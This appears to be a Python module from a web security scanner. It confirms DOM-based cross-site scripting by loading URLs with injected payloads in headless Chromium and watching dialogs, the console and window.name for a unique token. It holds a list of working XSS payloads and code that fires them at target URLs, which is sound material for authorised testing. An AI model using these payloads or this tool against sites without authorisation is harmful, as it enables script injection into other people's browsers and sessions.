"""Real-browser DOM-XSS confirmation using Playwright (Chromium, headless).

Oracle: a unique token is embedded in the payload (e.g. alert('VHXSS-<token>')). The page's
dialog/console/`window.name` channels are watched; if our token comes back, injected JavaScript
actually executed in the page's origin -> the XSS is confirmed (not merely reflected).

Dialogs are captured and dismissed programmatically, so nothing blocks. Optional and lazy: if
Playwright or its browser are not installed, `available()` is False and the XSS skill simply keeps
its static (reflected/potential) results.
"""
from __future__ import annotations

import asyncio
import secrets
from dataclasses import dataclass, field
from typing import Any

_AVAILABLE: bool | None = None


def available() -> bool:
    global _AVAILABLE
    if _AVAILABLE is not None:
        return _AVAILABLE
    try:
        from playwright.async_api import async_playwright  # noqa: F401
        from playwright._impl._driver import compute_driver_executable  # noqa: F401
        _AVAILABLE = True
    except Exception:
        _AVAILABLE = False
    return _AVAILABLE


def status() -> dict[str, Any]:
    return {"available": available(), "engine": "playwright-chromium"}


@dataclass
class VerifyResult:
    confirmed: bool
    url: str
    param: str | None
    payload: str | None = None
    channel: str | None = None          # dialog | console | window.name
    detail: str = ""
    tried: list[str] = field(default_factory=list)
    error: str | None = None


# Context-aware payloads. {tok} is the unique proof token; the script calls alert(tok) so the
# captured dialog message proves OUR injected code ran. svg/img/script cover common HTML contexts.
DEFAULT_PAYLOADS = [
    '<img src=x onerror="alert(\'{tok}\')">',
    '"><img src=x onerror="alert(\'{tok}\')">',
    '<svg onload="alert(\'{tok}\')">',
    '"><svg onload=alert(\'{tok}\')>',
    "';alert('{tok}');//",
    '</script><script>alert(\'{tok}\')</script>',
    'javascript:alert(\'{tok}\')',
]


async def _run_one(browser, url: str, token: str, headers: dict | None, cookies: list | None,
                   timeout_ms: int) -> tuple[bool, str | None, str]:
    """Run one payload in a fresh context on an already-launched browser."""
    hit = {"channel": None, "detail": ""}
    context = await browser.new_context(ignore_https_errors=True, extra_http_headers=headers or {})
    try:
        if cookies:
            try:
                await context.add_cookies(cookies)
            except Exception:
                pass
        page = await context.new_page()

        async def on_dialog(dialog):
            if token in (dialog.message or ""):
                hit["channel"] = hit["channel"] or "dialog"
                hit["detail"] = f"alert()/confirm() fired with our token: {dialog.message[:80]}"
            try:
                await dialog.dismiss()
            except Exception:
                pass

        def on_console(msg):
            try:
                if token in msg.text:
                    hit["channel"] = hit["channel"] or "console"
                    hit["detail"] = hit["detail"] or f"console carried our token: {msg.text[:80]}"
            except Exception:
                pass

        page.on("dialog", lambda d: asyncio.create_task(on_dialog(d)))
        page.on("console", on_console)
        try:
            await page.goto(url, wait_until="load", timeout=timeout_ms)
        except Exception:
            pass  # a timeout still lets handlers fire for already-rendered content
        await page.wait_for_timeout(min(1200, timeout_ms))
        if not hit["channel"]:
            try:
                wn = await page.evaluate("() => window.name")
                if wn and token in wn:
                    hit["channel"], hit["detail"] = "window.name", "payload set window.name to our token"
            except Exception:
                pass
        return (hit["channel"] is not None, hit["channel"], hit["detail"])
    finally:
        await context.close()


async def verify(url_template: str, param: str | None, *, headers: dict | None = None,
                 cookies: list | None = None, payloads: list[str] | None = None,
                 timeout_ms: int = 7000, max_payloads: int = 5) -> VerifyResult:
    """url_template must contain '{xss}' where the payload goes. Returns the first confirming payload."""
    if not available():
        return VerifyResult(False, url_template, param, error="playwright not available")
    from urllib.parse import quote
    from playwright.async_api import async_playwright
    payloads = (payloads or DEFAULT_PAYLOADS)[:max_payloads]
    tried = []
    try:
        async with async_playwright() as pw:
            browser = await pw.chromium.launch(headless=True, args=["--no-sandbox", "--disable-gpu"])
            try:
                for raw in payloads:
                    token = "VHXSS" + secrets.token_hex(4)
                    payload = raw.format(tok=token)
                    url = url_template.replace("{xss}", quote(payload, safe=""))
                    tried.append(payload)
                    ok, channel, detail = await _run_one(browser, url, token, headers, cookies, timeout_ms)
                    if ok:
                        return VerifyResult(True, url, param, payload=payload, channel=channel,
                                            detail=detail, tried=tried)
            finally:
                await browser.close()
    except Exception as e:
        return VerifyResult(False, url_template, param, tried=tried, error=f"{type(e).__name__}: {e}")
    return VerifyResult(False, url_template, param, tried=tried)


async def verify_many(candidates: list[tuple[str, str | None]], *, headers: dict | None = None,
                      cookies: list | None = None, payloads: list[str] | None = None,
                      timeout_ms: int = 7000, max_payloads: int = 5,
                      on_check=None) -> list[VerifyResult]:
    """Verify several (url_template, param) candidates reusing a single browser launch.
    `on_check(url_template)` is called before each candidate (for scope/budget accounting)."""
    from urllib.parse import quote
    from playwright.async_api import async_playwright
    payloads = (payloads or DEFAULT_PAYLOADS)[:max_payloads]
    results: list[VerifyResult] = []
    if not available() or not candidates:
        return results
    try:
        async with async_playwright() as pw:
            browser = await pw.chromium.launch(headless=True, args=["--no-sandbox", "--disable-gpu"])
            try:
                for tpl, param in candidates:
                    if on_check and on_check(tpl) is False:
                        break
                    tried, found = [], None
                    for raw in payloads:
                        token = "VHXSS" + secrets.token_hex(4)
                        payload = raw.format(tok=token)
                        url = tpl.replace("{xss}", quote(payload, safe=""))
                        tried.append(payload)
                        ok, channel, detail = await _run_one(browser, url, token, headers, cookies, timeout_ms)
                        if ok:
                            found = VerifyResult(True, url, param, payload=payload, channel=channel,
                                                 detail=detail, tried=tried)
                            break
                    results.append(found or VerifyResult(False, tpl, param, tried=tried))
            finally:
                await browser.close()
    except Exception as e:
        results.append(VerifyResult(False, "batch", None, error=f"{type(e).__name__}: {e}"))
    return results
